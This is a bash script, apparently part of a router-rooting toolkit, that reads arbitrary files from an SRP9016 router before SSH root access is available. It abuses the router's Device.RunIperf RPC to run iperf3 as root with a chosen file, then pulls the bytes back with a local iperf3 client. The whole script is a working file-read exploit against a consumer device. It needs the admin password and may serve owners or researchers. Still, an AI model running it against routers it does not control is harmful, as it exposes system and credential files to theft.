#!/bin/bash
# Read a file from the router before SSH root is available.
#
# The router runs iperf3 in server mode as root via Device.RunIperf (-F file),
# then a local iperf3 client connects with -R and saves the received bytes.
#
# Usage:
#   SRP9016_PASSWORD=... ./reverse_read.sh <ROUTER_IP> <REMOTE_PATH> <LOCAL_OUT> [PORT]
#
# Requires: python3, iperf3 in PATH (or set IPERF3=/path/to/iperf3), and WiFi/LAN
# reachability to the router. The password can also be entered by alien_rpc.py
# if SRP9016_PASSWORD is not set.
set -u

if [ $# -lt 3 ]; then
  echo "usage: $0 <ROUTER_IP> <REMOTE_PATH> <LOCAL_OUT> [PORT]" >&2
  exit 2
fi

ROUTER_IP="$1"
RPATH="$2"
OUT="$3"
PORT="${4:-5201}"
IPERF3="${IPERF3:-iperf3}"
HERE="$(cd "$(dirname "$0")" && pwd)"
OUTDIR="$(dirname "$OUT")"
OUTNAME="$(basename "$OUT")"

if [ -z "${SRP9016_PASSWORD:-}" ]; then
  read -rsp "Admin password: " SRP9016_PASSWORD
  echo
  export SRP9016_PASSWORD
fi

mkdir -p "$OUTDIR"
rm -f "$OUT"

timeout 40 python3 "$HERE/alien_rpc.py" --host "$ROUTER_IP" --timeout 15 \
  --call Device RunIperf "{\"timeout\":45,\"args\":[\"-s\",\"-p\",\"$PORT\",\"-1\",\"-F\",\"$RPATH\"]}" \
  >/tmp/rr_rpc.log 2>&1 &
RPC_PID=$!

# Give the router a moment to start iperf3 listening before the client connects.
sleep 2

"$IPERF3" -c "$ROUTER_IP" -p "$PORT" -t 1 -R -F "$OUT" >/tmp/rr_client.log 2>&1
CRC=$?
wait "$RPC_PID"
RC=$?

if [ $RC -ne 0 ]; then
  echo "RPC_FAIL rc=$RC"
  tail -3 /tmp/rr_rpc.log >&2
fi
if [ $CRC -ne 0 ]; then
  echo "CLIENT_FAIL rc=$CRC" >&2
  tail -4 /tmp/rr_client.log >&2
  exit 1
fi
if [ $RC -ne 0 ]; then
  exit 1
fi
if [ -f "$OUT" ]; then
  echo "OK size=$(wc -c < "$OUT") sha256=$(sha256sum "$OUT" | cut -d' ' -f1)"
else
  echo "NO_FILE" >&2
  exit 1
fi
